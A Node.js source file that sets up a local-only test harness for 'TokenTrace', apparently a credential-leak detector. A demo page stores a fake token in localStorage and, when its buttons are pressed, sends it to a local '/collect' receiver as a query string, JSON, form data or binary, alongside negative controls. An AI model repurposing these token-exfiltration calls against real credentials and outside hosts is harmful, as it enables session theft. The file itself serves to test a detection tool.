import http from "node:http";
import { pathToFileURL } from "node:url";

export const DEMO_DUMMY_TOKEN = "tt-demo-access+token/7f9a1b2c3d4e5f6g7h8i9j0k";

export function buildVictimHtml(receiverOrigin) {
  const similarToken = `${DEMO_DUMMY_TOKEN.slice(0, -1)}Z`;
  return `<!doctype html>
<html><head><meta charset="utf-8"><title>TokenTrace Victim Demo</title>
<style>body{font:16px system-ui;max-width:740px;margin:50px auto;padding:0 20px;background:#f4f6f3;color:#172018}main{background:white;border:1px solid #d8e0d8;border-radius:14px;padding:28px}button{padding:10px 14px;margin:8px 8px 0 0;border:0;border-radius:8px;background:#25351f;color:white;cursor:pointer}button.secondary{background:#465446}code{background:#edf1eb;padding:3px 6px;border-radius:4px}.note{color:#536153}</style></head>
<body><main><h1>TokenTrace controlled test site</h1>
<p>This local-only page uses a <strong>fake demonstration credential</strong>. Never replace it with a real account token.</p>
<p>Credential source: <code>localStorage.access_token</code></p>
<button id="leakQuery">P1: Query parameter exposure</button>
<button id="leakJson">P2: JSON credential exposure</button>
<button id="leakEncoded">P3: URL-encoded exposure</button>
<button id="leakBinary" class="secondary">P4: Oversized binary (100 KiB + 1 B)</button>
<button id="safe" class="secondary">P5: Unrelated telemetry</button>
<button id="leakSimilar" class="secondary">P8: Similar non-matching value</button>
<button id="leakMalformedJson" class="secondary">P9: Malformed JSON</button>
<p id="result" class="note">Load the TokenTrace extension, enable monitoring for this tab, then run a simulation.</p>
<script>
const dummyTokenValue = ${JSON.stringify(DEMO_DUMMY_TOKEN)};
const similarTokenValue = ${JSON.stringify(similarToken)};
localStorage.setItem('access_token', dummyTokenValue);
const receiver = ${JSON.stringify(`${receiverOrigin}/collect`)};
const result = document.getElementById('result');
document.getElementById('leakQuery').onclick = async () => {
  await fetch(receiver + '?token=' + encodeURIComponent(dummyTokenValue), {method:'GET'});
  result.textContent = 'P1 query parameter simulation sent. Expected: exposure alert unless receiver is trusted.';
};
document.getElementById('leakJson').onclick = async () => {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'demo',nested:{session:dummyTokenValue}})});
  result.textContent = 'P2 JSON simulation sent. Expected: exposure alert unless receiver is trusted.';
};
document.getElementById('leakEncoded').onclick = async () => {
  const body = new URLSearchParams({event:'demo', token:dummyTokenValue});
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/x-www-form-urlencoded'}, body});
  result.textContent = 'P3 URL-encoded simulation sent. Expected: exposure alert unless receiver is trusted.';
};
document.getElementById('leakBinary').onclick = async () => {
  const payload = new Uint8Array(100 * 1024 + 1);
  payload.fill(0xff);
  payload[0] = 0x00;
  const tokenBytes = new TextEncoder().encode(dummyTokenValue);
  payload.set(tokenBytes, 16);
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/octet-stream'}, body:payload});
  result.textContent = 'P4 oversized binary simulation sent (100 KiB + 1 B). Expected: no alert.';
};
document.getElementById('safe').onclick = async () => {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'heartbeat',count:1})});
  result.textContent = 'P5 benign telemetry sent. Expected: no alert.';
};
document.getElementById('leakSimilar').onclick = async () => {
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({event:'demo',session:similarTokenValue})});
  result.textContent = 'P8 similar non-matching value sent. Expected: no alert.';
};
document.getElementById('leakMalformedJson').onclick = async () => {
  const broken = '{"event":"demo","session":' + JSON.stringify(dummyTokenValue);
  await fetch(receiver, {method:'POST', headers:{'Content-Type':'application/json'}, body:broken});
  result.textContent = 'P9 malformed JSON sent. Expected: no crash and no alert.';
};
</script></main></body></html>`;
}

export function createDemoServers({ victimPort = 4173, receiverPort = 4174, log = console.log } = {}) {
  let activeReceiverOrigin = `http://127.0.0.1:${receiverPort}`;

  const victim = http.createServer((req, res) => {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Access-Control-Allow-Origin": "*" });
    res.end(buildVictimHtml(activeReceiverOrigin));
  });

  const receiver = http.createServer((req, res) => {
    if (req.method === "OPTIONS") {
      res.writeHead(204, {
        "Access-Control-Allow-Origin": "*",
        "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
        "Access-Control-Allow-Headers": "Content-Type"
      });
      return res.end();
    }
    let bytes = 0;
    req.on("data", chunk => { bytes += chunk.length; });
    req.on("end", () => {
      let routePath = "/";
      try { routePath = new URL(req.url || "/", "http://127.0.0.1").pathname; } catch {}
      // Deliberately log only safe metadata (never the body, query string, or dummy token).
      log(`[demo receiver] ${req.method} ${routePath} · ${bytes} bytes received · body/query not logged`);
      res.writeHead(204, { "Access-Control-Allow-Origin": "*" });
      res.end();
    });
  });

  async function start() {
    await new Promise((resolve, reject) => {
      receiver.once("error", reject);
      receiver.listen(receiverPort, "127.0.0.1", resolve);
    });
    const actualReceiverPort = receiver.address().port;
    activeReceiverOrigin = `http://127.0.0.1:${actualReceiverPort}`;

    await new Promise((resolve, reject) => {
      victim.once("error", reject);
      victim.listen(victimPort, "127.0.0.1", resolve);
    });
    const actualVictimPort = victim.address().port;
    return {
      victimOrigin: `http://127.0.0.1:${actualVictimPort}`,
      receiverOrigin: activeReceiverOrigin
    };
  }

  async function close() {
    await Promise.all([
      new Promise(resolve => victim.close(() => resolve())),
      new Promise(resolve => receiver.close(() => resolve()))
    ]);
  }

  return { victim, receiver, start, close };
}

const isMain = process.argv[1] && pathToFileURL(process.argv[1]).href === import.meta.url;
if (isMain) {
  const victimPort = Number(process.env.TOKENTRACE_VICTIM_PORT || 4173);
  const receiverPort = Number(process.env.TOKENTRACE_RECEIVER_PORT || 4174);
  const demo = createDemoServers({ victimPort, receiverPort });
  const { victimOrigin, receiverOrigin } = await demo.start();
  console.log(`Victim demo: ${victimOrigin}`);
  console.log(`Receiver demo: ${receiverOrigin} (body and query are never logged)`);
}
